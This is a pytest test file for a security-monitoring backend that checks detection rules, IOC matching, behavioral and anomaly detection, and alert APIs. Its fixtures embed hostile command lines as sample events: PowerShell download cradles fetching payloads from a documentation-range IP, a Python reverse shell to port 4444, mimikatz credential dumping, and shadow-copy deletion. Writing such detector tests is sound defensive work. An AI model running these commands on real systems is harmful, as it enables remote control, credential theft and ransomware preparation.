import pytest
from datetime import datetime, timezone, timedelta
import uuid

from fastapi.testclient import TestClient
from sqlalchemy.orm import Session

from app.main import app
from app.models.event import SecurityEvent
from app.models.alert import Alert
from app.models.user import User
from app.core.security import create_access_token
from app.detection.deterministic.rules import (
    BruteForceRule,
    SuspiciousPowerShellRule,
    EncodedPowerShellRule,
    CredentialDumpingRule,
    SuspiciousProcessExecRule,
    PrivilegeEscalationRule,
    SuspiciousDNSRule,
    LateralMovementRule,
    ImpossibleTravelRule,
)
from app.detection.deterministic.engine import deterministic_engine
from app.detection.ioc.engine import ioc_engine, IOCRecord
from app.detection.behavioral.engine import behavioral_engine
from app.detection.ml.isolation_forest import ml_detector
from app.detection.coordinator import detection_coordinator
from app.detection.evaluation.evaluator import detection_evaluator


@pytest.fixture
def analyst_headers(db_session: Session):
    analyst = db_session.query(User).filter(User.username == "analyst").first()
    token = create_access_token(
        subject=str(analyst.id), roles=["SOC_ANALYST"]
    )
    return {"Authorization": f"Bearer {token}"}


@pytest.fixture
def admin_headers(db_session: Session):
    admin = db_session.query(User).filter(User.username == "admin").first()
    token = create_access_token(
        subject=str(admin.id), roles=["ADMIN"]
    )
    return {"Authorization": f"Bearer {token}"}


def test_deterministic_brute_force_rule():
    rule = BruteForceRule()
    now = datetime.now(timezone.utc)

    # 2 prior failures in context
    ctx = [
        SecurityEvent(
            event_id=str(uuid.uuid4()),
            timestamp=now - timedelta(minutes=4),
            event_type="authentication_failed",
            source="windows_security",
            user="victim_bob",
            source_ip="203.0.113.50",
            raw_event={"EventID": 4625},
        ),
        SecurityEvent(
            event_id=str(uuid.uuid4()),
            timestamp=now - timedelta(minutes=2),
            event_type="authentication_failed",
            source="windows_security",
            user="victim_bob",
            source_ip="203.0.113.50",
            raw_event={"EventID": 4625},
        ),
    ]

    # 3rd failure reaches threshold 3
    ev = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="authentication_failed",
        source="windows_security",
        user="victim_bob",
        source_ip="203.0.113.50",
        raw_event={"EventID": 4625},
    )

    result = rule.evaluate(ev, ctx)
    assert result is not None
    assert result["rule_id"] == "RULE_BRUTE_FORCE"
    assert result["failure_count"] == 3
    assert result["target_user"] == "victim_bob"


def test_deterministic_powershell_rules():
    susp_rule = SuspiciousPowerShellRule()
    enc_rule = EncodedPowerShellRule()
    now = datetime.now(timezone.utc)

    # Suspicious download cradle
    ev1 = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="process_creation",
        process_name="powershell.exe",
        command_line="powershell.exe -NoP -NonI -W Hidden -ExecutionPolicy Bypass (New-Object Net.WebClient).DownloadString('http://198.51.100.42/payload.ps1')",
    )
    res1 = susp_rule.evaluate(ev1, [])
    assert res1 is not None
    assert res1["rule_id"] == "RULE_SUSPICIOUS_POWERSHELL"
    assert len(res1["matched_patterns"]) >= 3

    # Encoded PowerShell
    ev2 = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="process_creation",
        process_name="powershell.exe",
        command_line="powershell.exe -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADQAMgAvAGIARQBhAEMAJwApAA==",
    )
    res2 = enc_rule.evaluate(ev2, [])
    assert res2 is not None
    assert res2["rule_id"] == "RULE_ENCODED_POWERSHELL"


def test_deterministic_credential_dumping_rule():
    rule = CredentialDumpingRule()
    now = datetime.now(timezone.utc)

    # Mimikatz CLI
    ev1 = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="process_creation",
        process_name="mimikatz.exe",
        command_line="mimikatz.exe sekurlsa::logonpasswords exit",
    )
    res1 = rule.evaluate(ev1, [])
    assert res1 is not None
    assert res1["rule_id"] == "RULE_CREDENTIAL_DUMPING"

    # LSASS Memory Handle
    ev2 = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="credential_access",
        process_name="unknown_injector.exe",
        raw_event={"target_process": "C:\\Windows\\System32\\lsass.exe", "access_mask": "0x1010"},
    )
    res2 = rule.evaluate(ev2, [])
    assert res2 is not None
    assert res2["rule_id"] == "RULE_CREDENTIAL_DUMPING"


def test_deterministic_process_exec_and_priv_esc():
    proc_rule = SuspiciousProcessExecRule()
    priv_rule = PrivilegeEscalationRule()
    now = datetime.now(timezone.utc)

    # Shadow Copy Deletion (Ransomware precursor)
    ev_vss = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="process_creation",
        process_name="vssadmin.exe",
        command_line="vssadmin.exe delete shadows /all /quiet",
    )
    res_vss = proc_rule.evaluate(ev_vss, [])
    assert res_vss is not None
    assert res_vss["rule_id"] == "RULE_SUSPICIOUS_PROCESS_EXEC"
    assert res_vss["recommended_severity"] == "CRITICAL"

    # AWS IAM Escalation
    ev_iam = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="iam_policy_change",
        source="aws_cloudtrail",
        user="rogue_contractor",
        action="AttachUserPolicy",
        raw_event={"policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"},
    )
    res_iam = priv_rule.evaluate(ev_iam, [])
    assert res_iam is not None
    assert res_iam["rule_id"] == "RULE_PRIVILEGE_ESCALATION"


def test_deterministic_dns_and_lateral_movement():
    dns_rule = SuspiciousDNSRule()
    lat_rule = LateralMovementRule()
    now = datetime.now(timezone.utc)

    # High-Entropy DGA DNS Query
    ev_dns = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="dns_query",
        source="core_dns",
        domain="xq7k9z1m8p4b2w0v5j3l6y9t1a4r8c.net",
    )
    res_dns = dns_rule.evaluate(ev_dns, [])
    assert res_dns is not None
    assert res_dns["rule_id"] == "RULE_SUSPICIOUS_DNS"

    # PsExec Remote Execution
    ev_psexec = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="service_creation",
        source="windows_system",
        host="DC-01.corp.internal",
        raw_event={"EventID": 7045, "ServiceName": "PSEXESVC"},
    )
    res_psexec = lat_rule.evaluate(ev_psexec, [])
    assert res_psexec is not None
    assert res_psexec["rule_id"] == "RULE_LATERAL_MOVEMENT"


def test_deterministic_impossible_travel():
    rule = ImpossibleTravelRule()
    now = datetime.now(timezone.utc)

    # Login 1 from London IP
    ctx = [
        SecurityEvent(
            event_id=str(uuid.uuid4()),
            timestamp=now - timedelta(minutes=5),
            event_type="authentication_success",
            user="charlie_director",
            source_ip="81.2.69.142",  # London
        )
    ]

    # Login 2 from Tokyo IP 5 minutes later
    ev = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="authentication_success",
        user="charlie_director",
        source_ip="133.242.0.1",  # Tokyo
    )

    res = rule.evaluate(ev, ctx)
    assert res is not None
    assert res["rule_id"] == "RULE_IMPOSSIBLE_TRAVEL"
    assert res["user"] == "charlie_director"


def test_ioc_matching_ip_domain_url_hash():
    now = datetime.now(timezone.utc)

    # 1. Malicious C2 IP
    ev_ip = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="network_connection",
        destination_ip="198.51.100.42",
        source_ip="10.0.4.15",
    )
    alerts_ip = ioc_engine.evaluate_event(ev_ip)
    assert len(alerts_ip) >= 1
    assert alerts_ip[0]["source"] == "ioc_match"
    assert "COBALT_STRIKE" in alerts_ip[0]["evidence"]["ioc_record"]["tags"] or "C2" in alerts_ip[0]["title"]

    # 2. Malicious C2 Domain
    ev_dom = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="dns_query",
        domain="malicious-c2-beacon.com",
    )
    alerts_dom = ioc_engine.evaluate_event(ev_dom)
    assert len(alerts_dom) >= 1
    assert alerts_dom[0]["detection_rule"].startswith("IOC_MATCH_DOMAIN")

    # 3. Malicious URL
    ev_url = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="process_creation",
        command_line="powershell -c (New-Object Net.WebClient).DownloadFile('http://198.51.100.42/bEaC', 'payload.dll')",
    )
    alerts_url = ioc_engine.evaluate_event(ev_url)
    assert len(alerts_url) >= 1
    assert alerts_url[0]["detection_rule"].startswith("IOC_MATCH_URL")

    # 4. Known File Hash (Mimikatz)
    ev_hash = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="file_write",
        file_hash="a1b2c3d4e5f67890123456789abcdef0123456789abcdef0123456789abcdef0",
    )
    alerts_hash = ioc_engine.evaluate_event(ev_hash)
    assert len(alerts_hash) >= 1
    assert alerts_hash[0]["detection_rule"].startswith("IOC_MATCH_FILE_HASH")


def test_behavioral_compromise_chain_sequence():
    now = datetime.now(timezone.utc)
    user = "alice_sim"
    host = "WKSTN-77.corp.internal"

    # 4-stage intrusion sequence
    e1 = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now - timedelta(minutes=15),
        event_type="authentication_failed",
        user=user,
        host=host,
        source_ip="203.0.113.15",
    )
    e2 = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now - timedelta(minutes=12),
        event_type="authentication_success",
        user=user,
        host=host,
        source_ip="203.0.113.15",
    )
    e3 = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now - timedelta(minutes=8),
        event_type="process_creation",
        user=user,
        host=host,
        process_name="powershell.exe",
        command_line="powershell.exe -enc SQBFAFgA...",
    )
    e4 = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now - timedelta(minutes=2),
        event_type="network_connection",
        user=user,
        host=host,
        destination_ip="198.51.100.42",
    )

    # Ingest e4 with e1, e2, e3 as context
    alerts = behavioral_engine.evaluate_event(e4, [e1, e2, e3])
    assert len(alerts) >= 1
    comp_alert = next((a for a in alerts if a["detection_rule"] == "BEHAVIORAL_COMPROMISE_CHAIN"), None)
    assert comp_alert is not None
    assert comp_alert["severity"] == "CRITICAL"
    assert comp_alert["confidence"] == 95
    assert len(comp_alert["evidence"]["sequence_stages"]) == 4


def test_ml_isolation_forest_anomaly_detection():
    now = datetime.now(timezone.utc)

    # Create anomalous off-hours burst with high entropy command and failed auths
    ctx = [
        SecurityEvent(
            event_id=str(uuid.uuid4()),
            timestamp=now.replace(hour=2, minute=10),
            event_type="authentication_failed",
            user="night_operator",
            host="PROD-DB-01",
            source_ip="10.0.0.8",
        )
        for _ in range(8)
    ]
    ev = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now.replace(hour=2, minute=15),
        event_type="process_creation",
        user="night_operator",
        host="PROD-DB-01",
        command_line="python -c \"import socket,subprocess,os;s=socket.socket();s.connect(('198.51.100.42',4444));os.dup2(s.fileno(),0);subprocess.call(['/bin/sh','-i'])\"",
        destination_ip="198.51.100.42",
    )

    inference = ml_detector.evaluate(ev, ctx)
    assert "anomaly_score" in inference
    assert "prediction" in inference
    assert inference["model_name"] == "IsolationForestAnomalyDetector"
    assert inference["model_version"] == "v1.0.0"
    assert len(inference["features_used"]) == 7

    # Alert generated respects non-hyperbolic guardrail
    alert = ml_detector.generate_alert_if_anomaly(ev, ctx)
    if alert:
        assert alert["severity"] in ["LOW", "MEDIUM"]
        assert "Statistical Anomaly" in alert["title"]
        assert alert["source"] == "ml_anomaly"


def test_detection_coordinator_end_to_end(db_session: Session):
    now = datetime.now(timezone.utc)

    # Ingest event that triggers deterministic rule
    ev = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="process_creation",
        source="crowdstrike_edr",
        process_name="vssadmin.exe",
        command_line="vssadmin.exe delete shadows /all /quiet",
        host="FIN-SERVER-01",
        user="admin_svc",
    )
    db_session.add(ev)
    db_session.commit()
    db_session.refresh(ev)

    created_alerts = detection_coordinator.evaluate_event(db_session, ev)
    assert len(created_alerts) >= 1
    first_alert = created_alerts[0]
    assert first_alert.severity in ["HIGH", "CRITICAL"]
    assert first_alert.alert_id is not None
    assert first_alert.detection_rule == "RULE_SUSPICIOUS_PROCESS_EXEC"

    # Test deduplication: evaluating same event again should not create duplicate alert
    second_run = detection_coordinator.evaluate_event(db_session, ev)
    assert len(second_run) == 0


def test_alert_lifecycle_status_transitions(client: TestClient, admin_headers: dict, db_session: Session):
    # Seed an alert
    alert = Alert(
        alert_id=str(uuid.uuid4()),
        title="Test Incident Alert",
        severity="HIGH",
        confidence=90,
        source="deterministic_rule",
        detection_rule="RULE_TEST",
        status="NEW",
    )
    db_session.add(alert)
    db_session.commit()
    db_session.refresh(alert)

    # Transition to INVESTIGATING
    res1 = client.patch(
        f"/api/v1/alerts/{alert.alert_id}/status",
        json={"status": "INVESTIGATING", "reason": "Analyst initiated forensic triage"},
        headers=admin_headers,
    )
    assert res1.status_code == 200
    assert res1.json()["status"] == "INVESTIGATING"

    # Transition to CONFIRMED
    res2 = client.patch(
        f"/api/v1/alerts/{alert.alert_id}/status",
        json={"status": "CONFIRMED", "reason": "Host memory dump confirmed malicious execution"},
        headers=admin_headers,
    )
    assert res2.status_code == 200
    assert res2.json()["status"] == "CONFIRMED"


def test_alert_apis_filtering_evidence_and_metadata(client: TestClient, analyst_headers: dict):
    # 1. Detection metadata
    res_meta = client.get("/api/v1/detection/metadata", headers=analyst_headers)
    assert res_meta.status_code == 200
    meta = res_meta.json()
    assert "layer_1_deterministic" in meta
    assert "layer_2_ioc" in meta
    assert "layer_3_behavioral" in meta
    assert "layer_4_machine_learning" in meta
    assert meta["layer_1_deterministic"]["active_rules_count"] >= 9

    # 2. List alerts with filters
    res_list = client.get("/api/v1/alerts/?severity=HIGH&limit=10", headers=analyst_headers)
    assert res_list.status_code == 200
    alerts = res_list.json()
    assert isinstance(alerts, list)

    # 3. Evidence endpoint
    if alerts:
        aid = alerts[0]["alert_id"]
        res_ev = client.get(f"/api/v1/alerts/{aid}/evidence", headers=analyst_headers)
        assert res_ev.status_code == 200
        ev_data = res_ev.json()
        assert "alert_id" in ev_data
        assert "raw_evidence" in ev_data


def test_detection_evaluator_benchmark_metrics():
    res = detection_evaluator.evaluate_benchmark()
    assert "dataset_summary" in res
    assert "confusion_matrix" in res
    assert "metrics" in res

    metrics = res["metrics"]
    # Ensure real numbers computed without NaN
    assert 0.0 <= metrics["precision"] <= 1.0
    assert 0.0 <= metrics["recall"] <= 1.0
    assert 0.0 <= metrics["f1_score"] <= 1.0
    assert 0.0 <= metrics["false_positive_rate"] <= 1.0
    assert 0.0 <= metrics["false_negative_rate"] <= 1.0
    assert 0.0 <= metrics["pr_auc"] <= 1.0

    # True attacks must achieve solid recall and precision
    assert metrics["precision"] >= 0.80
    assert metrics["recall"] >= 0.75
    assert metrics["false_positive_rate"] <= 0.05


def test_detection_operates_without_llm():
    """Verify the entire detection pipeline executes with zero LLM API dependency."""
    now = datetime.now(timezone.utc)
    ev = SecurityEvent(
        event_id=str(uuid.uuid4()),
        timestamp=now,
        event_type="credential_access",
        process_name="mimikatz.exe",
        command_line="mimikatz.exe sekurlsa::logonpasswords exit",
        file_hash="a1b2c3d4e5f67890123456789abcdef0123456789abcdef0123456789abcdef0",
        destination_ip="198.51.100.42",
    )

    # Evaluates purely algorithmic rules, IOC hashtables, state machines, and local Isolation Forest
    r1 = deterministic_engine.evaluate_event(ev, [])
    r2 = ioc_engine.evaluate_event(ev)
    r3 = behavioral_engine.evaluate_event(ev, [])
    r4 = ml_detector.evaluate(ev, [])

    assert len(r1) >= 1  # Credential dumping rule
    assert len(r2) >= 2  # Hash + IP match
    assert r4["prediction"] in [-1, 1]
